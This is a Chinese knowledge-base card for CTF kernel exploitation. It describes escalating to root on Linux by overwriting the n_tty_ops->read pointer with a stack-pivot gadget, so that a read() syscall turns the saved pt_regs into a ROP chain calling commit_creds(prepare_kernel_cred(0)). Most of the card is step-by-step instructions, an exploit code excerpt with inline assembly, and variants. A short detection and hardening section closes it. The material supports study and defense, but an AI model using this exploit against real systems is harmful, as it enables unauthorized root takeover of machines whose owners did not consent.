---
id: binary-pwn-kernel-n-tty-ops-read-hijack-pt-regs-stack-migration
title: n_tty_ops->read 全局函数表劫持：任意地址分配改写 read 指针，read 系统调用触发 pt_regs 栈迁移 ROP 提权并修复函数表
type: scenario
domain: binary
path: binary/pwn/kernel
technique: kernel-n-tty-ops-read-hijack-pt-regs-rop
aliases:
- n_tty_ops 劫持
- tty 函数表提权
- 全局函数表劫持
- add rsp 0xc8 ret
- pt_regs 栈迁移
- commit_creds prepare_kernel_cred ROP
- 修复 n_tty_ops
tags:
- kernel
- pwn
- tty
- n-tty-ops
- function-table
- pt-regs
- stack-migration
- rop
- commit-creds
- kpti
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-16'
verification:
  verified_by: verifier-V837
  verified_at: '2026-11-16T00:06:53+08:00'
  notes: 已对照原文核对：n_tty_ops 全局可写函数表、num/flags qword 为 0 可作 freelist NULL、目标 read 槽-0x20 双次 alloc、add rsp,0xc8;ret 栈迁移、r15~rbx 布置 ROP、swapgs_restore+0xc-2、提权后修复 read 槽均与 exp 一致；已把“开头为 owner、num、name”修正为内存布局描述。未验证点：未实际复现，槽位偏移与 gadget 需按目标内核镜像确认。
---

## 一句话结论

`n_tty_ops` 是内核里可写的全局 `struct tty_ldisc_ops` 函数表，终端上的 read/write/ioctl 都会经它分发；只要拥有「任意地址分配/任意写」能力，把 `n_tty_ops->read` 改成栈迁移 gadget（如 `add rsp, 0xc8; ret`），再用一次 `read()` 系统调用触发，就能让 syscall 入口压入内核栈底的 `pt_regs` 成为 ROP 链，执行 `commit_creds(prepare_kernel_cred(0))` 后经 `swapgs_restore_regs_and_return_to_usermode` 返回用户态拿 root，最后把 `read` 指针修回 `n_tty_read` 保持终端可用。

## 原理

- **n_tty_ops 是全局函数表**：`drivers/tty/n_tty.c` 定义 `static struct tty_ldisc_ops n_tty_ops`，包含 `open/close/flush_buffer/read/write/ioctl/...` 等函数指针。普通终端会话的每一次 `read`/`write`/`ioctl` 系统调用都会经 `tty_ldisc` 分发到这张表，因此它是提权的高价值目标；本环境该表未被 `const`/只读化（老内核常见），可被任意写直接修改。
- **布局便于链入 freelist**：`tty_ldisc_ops` 前部含 `owner`、`name`、`num`、`flags` 等成员，`read` 槽前 0x20 处正是 `num`/`flags` 所在的 8 字节（`num=N_TTY=0`）。利用「任意地址分配」把目标对象起点定在 `read` 槽 -0x20（即 `num` 槽），`num=0` 恰好让 freelist next 为 NULL，避免分配后崩溃。
- **只改一个指针**：定位 `n_tty_ops` 后，只覆盖 `read` 槽为栈迁移 gadget，保留 `open/close/flush_buffer` 等原有指针，减少副作用。
- **触发路径**：`read()` 系统调用 → `tty_read` → `n_tty_ops->read`。原文提到 `scanf("%c")` 也能触发，因为它本质就是 `read(0, ...)`；直接调用 `read` 系统调用最直接。
- **pt_regs 栈迁移的条件**：x86-64 syscall 入口 `entry_SYSCALL_64` 把用户寄存器按 `pt_regs` 布局压到**内核栈底**（内核栈只有一页）。通过函数指针劫持进入 gadget 时，rsp 与栈底 pt_regs 的相对偏移在该调用路径上是固定的；只需一条 `add rsp, 0xc8; ret` 就能把 rsp 抬到 pt_regs，随后 `ret` 依次把 r15、r14、…、rbx 的值当作 ROP 链执行。
- **ROP 链构造**：在用户态用内联汇编布置寄存器：r15=`pop rdi; ret`、r14=0、r13=`prepare_kernel_cred`、r12=`xchg rax, rdi; ret`、rbp=`commit_creds`、rbx=`swapgs_restore_regs_and_return_to_usermode`。syscall 进入内核后链为：`pop rdi` 取 0 → `prepare_kernel_cred(0)` 返回 cred 到 rax → `xchg rax, rdi` 把 cred 放入 rdi → `commit_creds(cred)` → KPTI 返回。
- **KPTI 返回**：`swapgs_restore_regs_and_return_to_usermode + 0xc - 2` 跳过前导栈操作，直接落到 `swapgs; iretq` 附近；返回用户态后 `getuid()==0`。
- **必须修复函数表**：提权后继续与终端交互（`system("/bin/sh")`）会再次调用被改坏的 `n_tty_ops->read`，导致崩溃；因此提权成功后第一时间通过同一任意写原语把 `read` 槽恢复为 `n_tty_read`，再起 shell。
- **与 seq_operations 路线的区别**：seqops 利用的是 slab 中的 per-open 对象（kmalloc-32 复用），本场景利用的是全局静态函数表，需要「任意地址分配/写」能力先落到 `n_tty_ops` 地址；触发入口是 tty read 而非 seq 文件 read，且多一步事后修复。

## 触发条件

- 已具备内核任意地址分配或任意写（如 SLUB freelist 投毒、UAF 写）。
- 内核 `n_tty_ops` 位于可写内核数据段（未做只读保护/CR0.WP 未阻止数据写），且能从符号/搜索函数指针定位其地址。
- 能拿到 `n_tty_read`、`add rsp, 0xc8; ret`、`pop rdi; ret`、`prepare_kernel_cred`、`commit_creds`、`swapgs_restore_regs_and_return_to_usermode` 的地址（KASLR 需先泄露内核基址）。
- 目标内核开启 KPTI（否则可直接 swapgs; iretq）；SMEP/SMAP 开启不影响内核 ROP。

## 利用步骤

1. 先用任意写原语确定 `n_tty_ops` 地址：在 `vmlinux`/`bzImage` 中搜 `n_tty_open/n_tty_close/n_tty_flush_buffer/n_tty_read` 连续函数指针，或 `grep n_tty_read /proc/kallsyms`（有权限时）后按镜像布局定位 read 槽。
2. 把任意分配目标设为 `read_slot - 0x20`（`num` 槽），分配后写对象：偏移 0 写 NULL（num）、偏移 8/0x10/0x18 保留 `n_tty_open/close/flush_buffer`、偏移 0x20 写 `add rsp, 0xc8; ret`。
3. 计算 ROP 相关地址并加 KASLR 偏移；准备用户态返回地址 `user_shell`、`user_cs`、`user_rflags`、`user_sp`、`user_ss`。
4. 内联汇编布置 r15~rbx，执行 `syscall`（read tty fd）触发 `n_tty_ops->read`，栈迁移到 pt_regs 后开始 ROP。
5. `commit_creds(prepare_kernel_cred(0))` 后经 `swapgs_restore_regs_and_return_to_usermode` 回到用户态，检查 `getuid()==0`。
6. 立即用同一原语把 `n_tty_ops->read` 修复为 `n_tty_read`，再 `system("/bin/sh")` 或读 flag。

## PoC

核心片段（摘自原文 exp，地址按目标镜像调整）：

```c
/* 任意地址分配落到 n_tty_ops.read 槽 - 0x20 */
data.ptr[0] = NULL;
data.ptr[1] = kernel_offset + N_TTY_OPEN;
data.ptr[2] = kernel_offset + N_TTY_CLOSE;
data.ptr[3] = kernel_offset + N_TTY_FLUSH_BUFFER;
data.ptr[4] = add_rsp_0xc8_ret;   /* 覆盖 read */
data.length = 0x28;
edit(fd, &data);

pop_rdi_ret = POP_RDI_RET + kernel_offset;
prepare_kernel_cred = PREPARE_KERNEL_CRED + kernel_offset;
xchg_rax_rdi_ret = XCHG_RAX_RDI_RET + kernel_offset;
commit_creds = COMMIT_CREDS + kernel_offset;
swapgs_restore_regs_and_return_to_usermode =
    SWAPGS_RESTORE_REGS_AND_RETURN_TO_USERMODE + kernel_offset + 0xc - 2;

__asm__(
    "mov r15, pop_rdi_ret;"
    "xor r14, r14;"
    "mov r13, prepare_kernel_cred;"
    "mov r12, xchg_rax_rdi_ret;"
    "mov rbp, commit_creds;"
    "mov rbx, swapgs_restore_regs_and_return_to_usermode;"
    "xor rax, rax;"
    "mov rdx, 0x8;"
    "mov rsi, rsp;"
    "xor rdi, rdi;"
    "syscall"                       /* read() 触发 n_tty_ops->read */
);

/* 提权后修复函数表，避免后续终端 I/O 崩溃 */
data.ptr[4] = N_TTY_READ + kernel_offset;
edit(fd, &data);
system("/bin/sh");
```

## 变体与关联

- **变体**：改 `n_tty_ops->ioctl` 等其他槽位并用 `fgets`/`scanf`/ioctl 触发；只改一个指针即可，pt_regs 偏移按触发路径重新测量。
- **变体**：栈迁移 gadget 可用 `pop rsp`、`xchg rsp, rax` 等替代；KPTI 关闭时直接 `swapgs; iretq`。
- **变体**：不用 pt_regs 时可在任意写后用其他 ROP 载体（如 pipe_buffer、msg_msg）布置栈。
- **关联**：[[binary-pwn-kernel-seqops-uaf-pt-regs-stack-migration]]（pt_regs 栈迁移与 KPTI 返回的通用讲解，本卡的触发目标不同）、[[binary-pwn-kernel-slub-freelist-poisoning-arbitrary-alloc-kaslr-leak]]（本场景的前置任意写原语）、[[binary-pwn-kernel-ret2dir-physmap-spray-rop-commit-creds]]、[[binary-pwn-kernel-kmem-cache-uaf-encoded-callback-hijack]]。
- **边界**：若 `n_tty_ops` 被只读保护（新内核对 `tty_ldisc_ops` 做 const 化或 CR0 写保护有效），需要先绕过写保护；`tty_ldisc_ops` 布局在不同内核版本有差异，需按目标镜像确认槽位偏移。

## 检测与防御

- **防御**：内核对 `tty_ldisc_ops` 等函数表只读化（`const` + ro_after_init）；修复 UAF/任意写根因；开启 `CONFIG_STRICT_KERNEL_RWX`。
- **加固**：KASLR + KPTI + SMEP/SMAP；限制普通用户对可疑字符设备的访问；开启 CFI（`CONFIG_CFI_CLANG`）拦截非法函数指针。
- **检测**：`n_tty_ops` 的 read 槽指向非 `n_tty_read` 的地址（如 `add rsp` gadget）；syscall 返回前内核栈上出现 ROP 链特征；`commit_creds` 调用参数为 `prepare_kernel_cred(0)` 结果；进程在 read 系统调用后突然 `uid=0`。
